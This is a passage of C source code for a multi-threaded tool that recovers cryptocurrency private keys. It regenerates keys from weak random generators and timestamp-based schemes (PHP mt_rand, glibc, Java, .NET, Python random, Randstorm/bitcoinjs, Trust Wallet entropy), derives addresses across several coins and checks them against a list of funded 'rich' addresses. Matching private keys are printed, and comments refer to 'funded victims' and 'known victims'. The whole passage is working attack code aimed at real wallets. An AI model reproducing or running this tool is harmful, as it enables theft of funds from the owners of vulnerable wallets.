        if (comp) {
            unsigned char rs[22], sh[20];
            rs[0] = 0x00; rs[1] = 0x14; memcpy(rs + 2, h, 20);
            hash160(rs, 22, sh);
            if (set_has(sh)) report(seed, tag, k, sh);
            if (check_taproot(ctx, ser + 1)) {
                char kh[65], hh[65]; hex(k, 32, kh); hex(ser + 1, 32, hh);
                printf("%u\t%s-taproot\t%s\t%s\n", seed, tag, kh, hh); fflush(stdout);
            }
        }
    }
}

static void check_node(secp256k1_context *ctx, uint32_t seed, const char *path, const node_t *n) {
    secp256k1_pubkey pub; size_t pl = 33; unsigned char ser[33], h[20];
    if (!secp256k1_ec_pubkey_create(ctx, &pub, n->k)) return;
    secp256k1_ec_pubkey_serialize(ctx, ser, &pl, &pub, SECP256K1_EC_COMPRESSED);
    hash160(ser, 33, h);
    if (set_has(h)) report(seed, path, n->k, h);
    /* P2SH-P2WPKH: hash160(0x0014 || hash160(pub)) */
    unsigned char rs[22], sh[20];
    rs[0] = 0x00; rs[1] = 0x14; memcpy(rs + 2, h, 20);
    hash160(rs, 22, sh);
    if (set_has(sh)) report(seed, path, n->k, sh);
    if (check_taproot(ctx, ser + 1)) {
        char kh[65], hh[65]; hex(n->k, 32, kh); hex(ser + 1, 32, hh);
        printf("%u\t%s-taproot\t%s\t%s\n", seed, path, kh, hh); fflush(stdout);
    }
}

#define MAX_PATHS 16
static uint32_t PATHS[MAX_PATHS][5];
static const char *PATH_NAMES[MAX_PATHS];
static int PATH_HARD[MAX_PATHS][5];
static int NPATHS = 0;
static char PATH_NAMEBUF[MAX_PATHS][48];

/* BIP44 coin types for the five target chains.  A key's hash160 is the
 * same on every chain, but a wallet derives it at m/44'/coin'/0'/0/0, so
 * a DOGE/BCH/BSV/BTG wallet needs its own coin-type path.  The BTC-only
 * set is kept as default so already-dispatched LCG chunks stay comparable;
 * pass an "all" suffix in the mode (e.g. lcg16807A16all) for the union. */
static void init_paths(int allcoin, int only44) {
    static const int ct44[] = {0, 3, 145, 236, 156};
    static const int ctseg[] = {0, 156};
    NPATHS = 0;
    if (!allcoin) {
        const int ps[3] = {44, 49, 84};
        int np = only44 ? 1 : 3;
        for (int i = 0; i < np; i++) {
            PATHS[NPATHS][0] = ps[i]; PATHS[NPATHS][1] = 0; PATHS[NPATHS][2] = 0;
            PATHS[NPATHS][3] = 0; PATHS[NPATHS][4] = 0;
            for (int d = 0; d < 5; d++) PATH_HARD[NPATHS][d] = (d < 3);
            snprintf(PATH_NAMEBUF[NPATHS], 48, "m/%d'/0'/0'/0/0", ps[i]);
            PATH_NAMES[NPATHS] = PATH_NAMEBUF[NPATHS];
            NPATHS++;
        }
        return;
    }
    for (unsigned i = 0; i < sizeof(ct44)/sizeof(ct44[0]); i++) {
        PATHS[NPATHS][0] = 44; PATHS[NPATHS][1] = ct44[i]; PATHS[NPATHS][2] = 0;
        PATHS[NPATHS][3] = 0; PATHS[NPATHS][4] = 0;
        for (int d = 0; d < 5; d++) PATH_HARD[NPATHS][d] = (d < 3);
        snprintf(PATH_NAMEBUF[NPATHS], 48, "m/44'/%d'/0'/0/0", ct44[i]);
        PATH_NAMES[NPATHS] = PATH_NAMEBUF[NPATHS];
        NPATHS++;
    }
    if (only44) return;
    for (int pi = 0; pi < 2; pi++) {
        int purpose = pi ? 84 : 49;
        for (unsigned i = 0; i < sizeof(ctseg)/sizeof(ctseg[0]); i++) {
            PATHS[NPATHS][0] = purpose; PATHS[NPATHS][1] = ctseg[i]; PATHS[NPATHS][2] = 0;
            PATHS[NPATHS][3] = 0; PATHS[NPATHS][4] = 0;
            for (int d = 0; d < 5; d++) PATH_HARD[NPATHS][d] = (d < 3);
            snprintf(PATH_NAMEBUF[NPATHS], 48, "m/%d'/%d'/0'/0/0", purpose, ctseg[i]);
            PATH_NAMES[NPATHS] = PATH_NAMEBUF[NPATHS];
            NPATHS++;
        }
    }
}

static int entropy_to_mnemonic(const unsigned char *ent, int eb, char *out, size_t outsz) {
    int ebits = eb * 8, cs = ebits / 32, total = ebits + cs, nw = total / 11;
    unsigned char h[32]; SHA256(ent, eb, h);
    size_t pos = 0;
    for (int w = 0; w < nw; w++) {
        int idx = 0;
        for (int b = 0; b < 11; b++) {
            int bp = w * 11 + b, bit;
            if (bp < ebits) bit = (ent[bp / 8] >> (7 - (bp % 8))) & 1;
            else { int cb = bp - ebits; bit = (h[cb / 8] >> (7 - (cb % 8))) & 1; }
            idx = (idx << 1) | bit;
        }
        const char *word = BIP39_WORDS[idx];
        size_t l = strlen(word);
        if (pos + l + 2 > outsz) return 0;
        if (w) out[pos++] = ' ';
        memcpy(out + pos, word, l); pos += l;
    }
    out[pos] = 0;
    return 1;
}

int main(int argc, char **argv) {
    if (argc < 2) { fprintf(stderr, "usage: %s direct|masterkey|bip32|bip39|words|wordsd [start count] [entropy_bytes]\n", argv[0]); return 1; }
    if (argc < 4 && strcmp(argv[1], "words") != 0 && strcmp(argv[1], "wordsd") != 0) { fprintf(stderr, "usage: %s direct|masterkey|bip32|bip39|words|wordsd [start count] [entropy_bytes]\n", argv[0]); return 1; }
    int is_direct = strcmp(argv[1], "direct") == 0;
    int is_mk = strcmp(argv[1], "masterkey") == 0;
    int is_words = strcmp(argv[1], "words") == 0 || strcmp(argv[1], "wordsd") == 0;
    int is_wordsd = strcmp(argv[1], "wordsd") == 0;
    /* lcg modes: lcg16807A_bip39 / lcg16807B_bip39 / lcg16807A_direct ... */
    int is_lcg = strncmp(argv[1], "lcg", 3) == 0;
    int lcg_mult = strstr(argv[1], "48271") ? 48271 : 16807;
    int lcg_vA = (is_lcg && argv[1][8] != 'B');
    int lcg_direct = is_lcg && strstr(argv[1], "direct") != NULL;
    int is_glibc = strncmp(argv[1], "glibc", 5) == 0;
    int glibc_vA = is_glibc && argv[1][5] != 'B';
    int glibc_direct = is_glibc && strstr(argv[1], "direct") != NULL;
    int is_java = strncmp(argv[1], "java", 4) == 0;
    int java_direct = is_java && strstr(argv[1], "direct") != NULL;
    /* msvc / net: Microsoft CRT rand() and .NET System.Random.  The "39"
     * suffix (msvc39/net39) selects BIP39 entropy; bare name = raw key. */
    int is_msvc = strncmp(argv[1], "msvc", 4) == 0;
    int msvc_direct = is_msvc && strstr(argv[1], "39") == NULL;
    int is_net = strncmp(argv[1], "net", 3) == 0;
    int net_direct = is_net && strstr(argv[1], "39") == NULL;
    int is_php31 = strncmp(argv[1], "php31", 5) == 0;
    int php31_big = is_php31 && strstr(argv[1], "31b") != NULL;
    int is_php = strncmp(argv[1], "php", 3) == 0 && !is_php31;
    int php_direct = is_php && strstr(argv[1], "direct") != NULL;
    int php_direct_new = php_direct && strstr(argv[1], "directn") != NULL;
    /* phpco / phpcon: PHPCoinAddress key at several 32-byte stream offsets. */
    int is_phpco = strncmp(argv[1], "phpco", 5) == 0;
    int phpco_new = is_phpco && argv[1][5] == 'n';
    /* phpall / phpalln: every byte offset 0..511 of the PHPCoinAddress
     * stream (covers interleaved mt_rand calls between generated keys). */
    int is_phpall = strncmp(argv[1], "phpall", 6) == 0;
    int phpall_new = is_phpall && argv[1][6] == 'n';
    int mt_off = 0;
    { const char *e = getenv("MT_OFF"); if (e && *e) mt_off = atoi(e); }
    if (mt_off < 0) mt_off = 0;
    if (mt_off > 4064) mt_off = 4064;
    int phpco_n = 1;
    if (is_phpco) {
        const char *p = argv[1] + 5 + (phpco_new ? 1 : 0);
        if (*p >= '0' && *p <= '9') phpco_n = atoi(p);
        if (phpco_n < 1) phpco_n = 1;
        if (mt_off + phpco_n * 32 > 4096) phpco_n = (4096 - mt_off) / 32;
        if (phpco_n < 1) phpco_n = 1;
    }
    int is_mtlow = strncmp(argv[1], "mtlow", 5) == 0;
    int mtlow_direct = is_mtlow && strstr(argv[1], "direct") != NULL;
    /* CPython random.seed(time()); common one-liner wallets. */
    int py_direct = strcmp(argv[1], "pydirect") == 0;
    int py_master = strcmp(argv[1], "pymaster") == 0;
    int py_sha256 = strcmp(argv[1], "pysha256") == 0;
    int py_randbytes = strcmp(argv[1], "pyrandbytes") == 0;
    int py_randint = strcmp(argv[1], "pyrandint") == 0;
    int py_random = strcmp(argv[1], "pyrandom") == 0;
    int py_directbe = strcmp(argv[1], "pydirectbe") == 0;
    int py_any = py_direct || py_master || py_sha256 || py_randbytes ||
                 py_randint || py_random || py_directbe;
    int is39 = strncmp(argv[1], "bip39", 5) == 0 ||
               (is_msvc && !msvc_direct) || (is_net && !net_direct) ||
               ((is_lcg || is_glibc || is_java || is_php || is_mtlow) &&
                !(lcg_direct || glibc_direct || java_direct || php_direct || is_phpco || mtlow_direct));
    /* sha256(<decimal timestamp>) style brainwallets: "shat", "shatd",
     * "shath" (hex form), "shathd" (double sha256 of hex form). */
    int is_shat = strcmp(argv[1], "shat") == 0;
    int is_shatd = strcmp(argv[1], "shatd") == 0;
    int is_shath = strcmp(argv[1], "shath") == 0;
    int is_shathd = strcmp(argv[1], "shathd") == 0;
    /* whole-second representations of float/ms clocks used by Python/JS:
     *   shatms  sha256("<unix_ms>") with ms = sec*1000
     *   shatf   sha256("<sec>.0")
     *   shatf6  sha256("<sec>.000000") */
    int is_shatms = strcmp(argv[1], "shatms") == 0;
    int is_shatf = strcmp(argv[1], "shatf") == 0;
    int is_shatf6 = strcmp(argv[1], "shatf6") == 0;
    /* md5/sha1/sha512 of the decimal or hex unix timestamp, used directly
     * as a private key.  1=md5t 2=md5th 3=sha1t 4=sha1th 5=sha512t
     * 6=sha512th */
    int hkind = 0;
    if (!strcmp(argv[1], "md5t")) hkind = 1;
    else if (!strcmp(argv[1], "md5th")) hkind = 2;
    else if (!strcmp(argv[1], "sha1t")) hkind = 3;
    else if (!strcmp(argv[1], "sha1th")) hkind = 4;
    else if (!strcmp(argv[1], "sha512t")) hkind = 5;
    else if (!strcmp(argv[1], "sha512th")) hkind = 6;
    else if (!strcmp(argv[1], "md5r")) hkind = 7;
    else if (!strcmp(argv[1], "md5rh")) hkind = 8;
    int is_addrsha = strcmp(argv[1], "addrsha") == 0;
    /* twmk: Trust Wallet LSB byte consumption, 32 bytes used as a raw
     * BIP32 seed (HMAC-SHA512 "Bitcoin seed") without any derivation. */
    int is_twmk = strcmp(argv[1], "twmk") == 0;
    int is_simple = is_direct || is_mk || lcg_direct || glibc_direct || java_direct || php_direct || is_phpco || mtlow_direct || msvc_direct || net_direct || is_twmk;
    /* Randstorm / bitcoinjs-lib 0.1.3 (V8 3.20 Math.random).  RS_* env
     * selects the browser model; start/count index into RS_BASE ms. */
    int is_rsjs = strncmp(argv[1], "rsjs", 4) == 0;
    if (is_rsjs) {
        const char *e;
        if ((e = getenv("RS_WIN")) && *e) g_rs_win = atoi(e);
        if ((e = getenv("RS_D0")) && *e) g_rs_d0 = (uint32_t)strtoul(e, 0, 0);
        if ((e = getenv("RS_D1")) && *e) g_rs_d1 = (uint32_t)strtoul(e, 0, 0);
        if ((e = getenv("RS_SKIPRAND")) && *e) g_rs_skiprand = atoi(e);
        if ((e = getenv("RS_SKIPMATH")) && *e) g_rs_skipmath = atoi(e);
        if ((e = getenv("RS_D0MAX")) && *e) g_rs_d0max = (uint32_t)strtoul(e, 0, 0);
        if ((e = getenv("RS_D1MAX")) && *e) g_rs_d1max = (uint32_t)strtoul(e, 0, 0);
        if ((e = getenv("RS_D0MIN")) && *e) g_rs_d0min = (uint32_t)strtoul(e, 0, 0);
        if ((e = getenv("RS_D1MIN")) && *e) g_rs_d1min = (uint32_t)strtoul(e, 0, 0);
        if ((e = getenv("RS_T1REL")) && *e) g_rs_t1rel = atoi(e);
        if ((e = getenv("RS_OFF")) && *e) g_rs_off = (uint32_t)strtoul(e, 0, 0);
        if ((e = getenv("RS_BASE")) && *e) g_rs_base = strtoull(e, 0, 0);
        if ((e = getenv("RS_TARGET")) && strlen(e) >= 40) {
            for (int i = 0; i < 20; i++) {
                int hi = e[2*i], lo = e[2*i+1];
                hi = (hi <= '9') ? hi - '0' : (hi | 32) - 'a' + 10;
                lo = (lo <= '9') ? lo - '0' : (lo | 32) - 'a' + 10;
                g_rs_tgt[i] = (unsigned char)((hi << 4) | lo);
            }
            g_rs_tgt_on = 1;
        }
    }
    uint64_t start = is_words ? 0 : strtoull(argv[2], 0, 0);
    uint64_t count = is_words ? 0 : strtoull(argv[3], 0, 0);
    int eb = (argc > 4) ? atoi(argv[4]) : 32;
    int allcoin = strstr(argv[1], "all") != NULL;
    int only44 = strstr(argv[1], "all44") != NULL || strstr(argv[1], "only44") != NULL;
    init_paths(allcoin, only44);

    g_bloom = calloc(BLOOM_BITS / 8, 1);
    if (!g_bloom) { perror("calloc"); return 1; }

    const char *pfxpath = getenv("UNION_PFX");
    if (pfxpath && *pfxpath) {
        int fd = open(pfxpath, O_RDONLY);
        if (fd < 0) { perror(pfxpath); return 1; }
        struct stat st; fstat(fd, &st);
        g_npfx = st.st_size / 8;
        g_pfx = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
        if (g_pfx == MAP_FAILED) { perror("mmap"); return 1; }
        for (size_t i = 0; i < g_npfx; i++) bloom_add(g_pfx + i * 8);
        close(fd);
    } else {
        const char *setpath = getenv("UNION_BIN");
        if (!setpath) setpath = "/opt/crypto/rich/union.bin";
        int fd = open(setpath, O_RDONLY);
        if (fd < 0) { perror(setpath); return 1; }
        struct stat st; fstat(fd, &st);
        g_nfull = st.st_size / 20;
        g_full = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
        if (g_full == MAP_FAILED) { perror("mmap"); return 1; }
        for (size_t i = 0; i < g_nfull; i++) bloom_add(g_full + i * 20);
        close(fd);
    }

    const char *tappath = getenv("UNION_TAP");
    if (tappath && *tappath) {
        int tfd = open(tappath, O_RDONLY);
        if (tfd >= 0) {
            struct stat tst; fstat(tfd, &tst);
            g_ntap = tst.st_size / 32;
            g_tap = mmap(NULL, tst.st_size, PROT_READ, MAP_PRIVATE, tfd, 0);
            if (g_tap != MAP_FAILED) {
                g_bloom_tap = calloc(BLOOM_BITS / 8, 1);
                for (size_t i = 0; i < g_ntap; i++) bloom_add_tap(g_tap + i * 32);
            }
            close(tfd);
        }
    }

    char **words = NULL;
    if (is_words) {
        char *line = NULL; size_t lc = 0; ssize_t r; size_t cap = 0;
        while ((r = getline(&line, &lc, stdin)) >= 0) {
            while (r > 0 && (line[r-1] == '\n' || line[r-1] == '\r')) line[--r] = 0;
            if (r == 0) continue;
            if (count == cap) { cap = cap ? cap * 2 : 1024; words = realloc(words, cap * sizeof(char*)); }
            words[count++] = strdup(line);
        }
        free(line);
        if (getenv("WORDS_VERBOSE")) fprintf(stderr, "# loaded %llu words\n", (unsigned long long)count);
    }

    unsigned char *src = NULL;
    unsigned char addrver = 0x00;
    if (is_addrsha) {
        const char *vs = getenv("ADDR_VER");
        if (vs && *vs) addrver = (unsigned char)strtoul(vs, NULL, 16);
        const char *sp = getenv("SRC_H160");
        if (!sp || !*sp) sp = "/opt/crypto/rich/union_full.h160";
        FILE *fp = fopen(sp, "r");
        if (!fp) { perror(sp); return 1; }
        char line[256];
        for (uint64_t i = 0; i < start; i++) if (!fgets(line, sizeof(line), fp)) break;
        src = malloc((size_t)count * 20);
        if (!src) { perror("malloc"); return 1; }
        uint64_t got = 0;
        while (got < count && fgets(line, sizeof(line), fp)) {
            unsigned char *d = src + got * 20; int ok = 1;
            for (int i = 0; i < 20; i++) {
                int hi = line[2*i], lo = line[2*i+1];
                hi = (hi <= '9') ? hi - '0' : (hi | 32) - 'a' + 10;
                lo = (lo <= '9') ? lo - '0' : (lo | 32) - 'a' + 10;
                if (hi < 0 || hi > 15 || lo < 0 || lo > 15) { ok = 0; break; }
                d[i] = (unsigned char)((hi << 4) | lo);
            }
            if (ok) got++;
        }
        fclose(fp);
        count = got;
        fprintf(stderr, "# loaded %llu source addresses\n", (unsigned long long)count);
    }

    uint64_t done = 0;
#ifdef _OPENMP
    #pragma omp parallel
#endif
    {
        secp256k1_context *ctx = secp256k1_context_create(SECP256K1_CONTEXT_SIGN);
        unsigned char ent[256], seed[64];
#ifdef _OPENMP
        #pragma omp for schedule(static)
#endif
        for (uint64_t j = 0; j < count; j++) {
            uint32_t s = (uint32_t)(start + j);
            if (is_words) {
                unsigned char h[32];
                SHA256((const unsigned char*)words[j], strlen(words[j]), h);
                if (is_wordsd) { unsigned char h2[32]; SHA256(h, 32, h2); memcpy(h, h2, 32); }
                check_priv(ctx, s, is_wordsd ? "wordsd" : "words", h);
#ifdef _OPENMP
                #pragma omp atomic
#endif
                done++;
                continue;
            }
            if (is_addrsha) {
                char addr[64];
                h160_to_p2pkh(src + j * 20, addr, addrver);
                unsigned char k[32];
                SHA256((const unsigned char*)addr, strlen(addr), k);
                check_priv(ctx, (uint32_t)j, "addrsha", k);
                done++;
                continue;
            }
            if (is_php31) {
                unsigned char k[32];
                php31_key(s, k, php31_big);
                check_priv(ctx, s, php31_big ? "php31b" : "php31", k);
                done++;
                continue;
            }
            if (hkind) {
                char sbuf[24]; int sl;
                int hexform = (hkind == 2 || hkind == 4 || hkind == 6 || hkind == 8);
                sl = hexform ? snprintf(sbuf, sizeof(sbuf), "%x", s)
                             : snprintf(sbuf, sizeof(sbuf), "%u", s);
                unsigned char h[64];
                const char *tag;
                if (hkind <= 2) {
                    /* md5($ts) in PHP/JS is a 32-char hex string, which is
                     * exactly a 32-byte private key. */
                    unsigned char d[16];
                    MD5((const unsigned char*)sbuf, sl, d);
                    for (int i = 0; i < 16; i++) snprintf((char*)h + 2*i, 3, "%02x", d[i]);
                    tag = hexform ? "md5th" : "md5t";
                } else if (hkind >= 7) {
                    /* md5 digest parsed as a 16-byte big-endian integer. */
                    unsigned char d[16]; memset(h, 0, 32);
                    MD5((const unsigned char*)sbuf, sl, d);
                    memcpy(h + 16, d, 16);
                    tag = hexform ? "md5rh" : "md5r";
                } else if (hkind <= 4) {
                    /* raw sha1 (20 bytes), left-padded to 32. */
                    unsigned char d[20]; memset(h, 0, 32);
                    SHA1((const unsigned char*)sbuf, sl, d);
                    memcpy(h + 12, d, 20);
                    tag = hexform ? "sha1th" : "sha1t";
                } else {
                    /* first 32 bytes of sha512 (substr of the hex digest). */
                    unsigned char d[64];
                    SHA512((const unsigned char*)sbuf, sl, d);
                    memcpy(h, d, 32);
                    tag = hexform ? "sha512th" : "sha512t";
                }
                check_priv(ctx, s, tag, h);
                done++;
                continue;
            }
            if (is_shatms || is_shatf || is_shatf6) {
                char sbuf[32]; int sl;
                if (is_shatms) sl = snprintf(sbuf, sizeof(sbuf), "%llu", (unsigned long long)s * 1000ULL);
                else if (is_shatf6) sl = snprintf(sbuf, sizeof(sbuf), "%u.000000", s);
                else sl = snprintf(sbuf, sizeof(sbuf), "%u.0", s);
                unsigned char h[32];
                SHA256((const unsigned char*)sbuf, sl, h);
                check_priv(ctx, s, is_shatms ? "shatms" : is_shatf6 ? "shatf6" : "shatf", h);
                done++;
                continue;
            }
            if (is_shat || is_shatd || is_shath || is_shathd) {
                char sbuf[24]; int sl;
                if (is_shath || is_shathd) sl = snprintf(sbuf, sizeof(sbuf), "%x", s);
                else sl = snprintf(sbuf, sizeof(sbuf), "%u", s);
                unsigned char h[32];
                SHA256((const unsigned char*)sbuf, sl, h);
                if (is_shatd || is_shathd) { unsigned char h2[32]; SHA256(h, 32, h2); memcpy(h, h2, 32); }
                check_priv(ctx, s, is_shathd ? "shathd" : is_shath ? "shath" : is_shatd ? "shatd" : "shat", h);
                done++;
                continue;
            }
            if (py_any) {
                unsigned char h[32];
                if (py_randbytes) py_bytes_randbytes(s, ent, 32);
                else if (py_randint) py_bytes_randint(s, ent, 32);
                else if (py_random) py_bytes_random(s, ent, 32);
                else if (py_directbe) py_bytes_words_be(s, ent, 32);
                else py_bytes_words(s, ent, 32);
                if (py_master) {
                    unsigned char I[64];
                    hmac512((const unsigned char*)"Bitcoin seed", 12, ent, 32, I);
                    check_priv(ctx, s, "pymaster", I);
                } else if (py_sha256) {
                    SHA256(ent, 32, h);
                    check_priv(ctx, s, "pysha256", h);
                } else {
                    const char *tag = py_randbytes ? "pyrandbytes" :
                                      py_randint ? "pyrandint" :
                                      py_random ? "pyrandom" :
                                      py_directbe ? "pydirectbe" : "pydirect";
                    check_priv(ctx, s, tag, ent);
                }
                done++;
                continue;
            }
            if (is_phpco) {
                /* Up to 128 keys (4096 mt outputs) per seed: PHPCoinAddress
                 * shops that never reseeded produced many addresses from one
                 * stream, and funded victims can sit far past the 16th key. */
                uint32_t s1[4096];
                int total = mt_off + phpco_n * 32;
                if (total > 4096) total = 4096;
                php_s1_stream(s, s1, total, !phpco_new);
                for (int k = 0; k < phpco_n; k++) {
                    int base = mt_off + k * 32;
                    if (base + 32 > total) break;
                    unsigned char kk[32];
                    for (int j = 0; j < 32; j++)
                        kk[j] = php_map_byte(s1[base + j], j == 0, !phpco_new);
                    char tag[32];
                    snprintf(tag, sizeof(tag), "%s%d", phpco_new ? "phpcon" : "phpco", k);
                    check_priv(ctx, s, tag, kk);
                }
                done++;
                continue;
            }
            if (is_phpall) {
                uint32_t s1[544];
                php_s1_stream(s, s1, 544, !phpall_new);
                for (int off = 0; off < 512; off++) {
                    unsigned char kk[32];
                    for (int j = 0; j < 32; j++)
                        kk[j] = php_map_byte(s1[off + j], j == 0, !phpall_new);
                    char tag[40];
                    snprintf(tag, sizeof(tag), "%s%d", phpall_new ? "phpalln" : "phpall", off);
                    check_priv(ctx, s, tag, kk);
                }
                done++;
                continue;
            }
            if (is_rsjs) {
                uint64_t s = g_rs_base + (start + j);
                if (g_rs_d0max || g_rs_d1max || g_rs_d0min || g_rs_d1min) {
                    unsigned char pool[256], kk[32];
                    rs_fill((uint32_t)s, pool);
                    for (uint32_t d0 = g_rs_d0min; d0 <= g_rs_d0max; d0++) {
                        uint32_t t0 = (uint32_t)s + d0;
                        for (uint32_t d1 = g_rs_d1min; d1 <= g_rs_d1max; d1++) {
                            uint32_t t1 = g_rs_t1rel ? (t0 + d1) : ((uint32_t)s + d1);
                            g_rs_cur_s = s; g_rs_cur_t0 = t0; g_rs_cur_t1 = t1;
                            rs_key_pt(pool, t0, t1, kk);
                            check_priv_rs(ctx, t0, kk);
                        }
                    }
                } else {
                    unsigned char kk[32];
                    rs_key(s, kk);
                    check_priv_rs(ctx, s, kk);
                }
                done++;
                continue;
            }
            if (is_simple) {
                const char *tag = "direct";
                if (lcg_direct) { lcg_bytes(s, lcg_mult, lcg_vA, ent, 32); tag = lcg_vA ? "lcgA_direct" : "lcgB_direct"; }
                else if (glibc_direct) { glibc_bytes(s, glibc_vA, ent, 32); tag = glibc_vA ? "glibcA_direct" : "glibcB_direct"; }
                else if (java_direct) { java_bytes(s, ent, 32); tag = "java_direct"; }
                else if (php_direct) { php_key_at(s, mt_off, ent, !php_direct_new); tag = php_direct_new ? "php_directn" : "php_direct"; }
                else if (mtlow_direct) { mt_bytes_low(s, ent, 32); tag = "mtlow_direct"; }
                else if (msvc_direct) { msvc_bytes(s, ent, 32); tag = "msvc"; }
                else if (net_direct) { net_bytes(s, ent, 32); tag = "net"; }
                /* Trust Wallet ec-new range: the BIP32 seed is the raw MT
                 * low-byte entropy and its length is the wallet's entropy
                 * size (16/24/32/256 bytes; 92/96 known victims are 192-bit
                 * = 24 bytes).  Honour eb instead of hardcoding 32. */
                else if (is_twmk) { mt_bytes_low(s, ent, eb > 0 && eb <= 256 ? eb : 32); tag = "twmk"; }
                else mt_bytes(s, ent, 32);
                if (is_direct) {
                    check_priv(ctx, s, "direct", ent);
                } else if (lcg_direct || glibc_direct || java_direct || php_direct || mtlow_direct || msvc_direct || net_direct) {
                    check_priv(ctx, s, tag, ent);
                } else {
                    unsigned char I[64];
                    int elen = (is_twmk && eb > 0 && eb <= 256) ? eb : 32;
                    hmac512((const unsigned char*)"Bitcoin seed", 12, ent, elen, I);
                    check_priv(ctx, s, is_twmk ? "twmk" : "masterkey", I);
                }
            } else {
                if (is_lcg) lcg_bytes(s, lcg_mult, lcg_vA, ent, eb);
                else if (is_glibc) glibc_bytes(s, glibc_vA, ent, eb);
                else if (is_java) java_bytes(s, ent, eb);
                else if (is_php) php_bytes(s, ent, eb);
                else if (is_mtlow) mt_bytes_low(s, ent, eb);
                else if (is_msvc) msvc_bytes(s, ent, eb);
                else if (is_net) net_bytes(s, ent, eb);
                else mt_bytes(s, ent, eb);
                if (is39) {
                    char mnem[512];
                    if (!entropy_to_mnemonic(ent, eb, mnem, sizeof(mnem))) continue;
                    PKCS5_PBKDF2_HMAC(mnem, (int)strlen(mnem), (const unsigned char*)"mnemonic", 8,
                                      2048, EVP_sha512(), 64, seed);
                } else {
                    memcpy(seed, ent, 32);
                }
                node_t master, cur;
                bip32_master(seed, is39 ? 64 : 32, &master);
                for (int p = 0; p < NPATHS; p++) {
                    cur = master; int ok = 1;
                    for (int d = 0; d < 5 && ok; d++) {
                        uint32_t idx = PATHS[p][d] | (PATH_HARD[p][d] ? 0x80000000u : 0);
                        node_t nx; if (!ckd(ctx, &cur, idx, PATH_HARD[p][d], &nx)) { ok = 0; break; }
                        cur = nx;
                    }
                    if (ok) check_node(ctx, s, PATH_NAMES[p], &cur);
                }
            }
#ifdef _OPENMP
            #pragma omp atomic
#endif
            done++;
            /* Per-thread progress; the old shared-counter test raced and
             * almost never printed. */
            if ((j & 0x3FFFF) == 0) {
                fprintf(stderr, "# %llu / %llu seeds\n",
                        (unsigned long long)(start + j), (unsigned long long)count);
            }
        }
        secp256k1_context_destroy(ctx);
    }
    return 0;
}
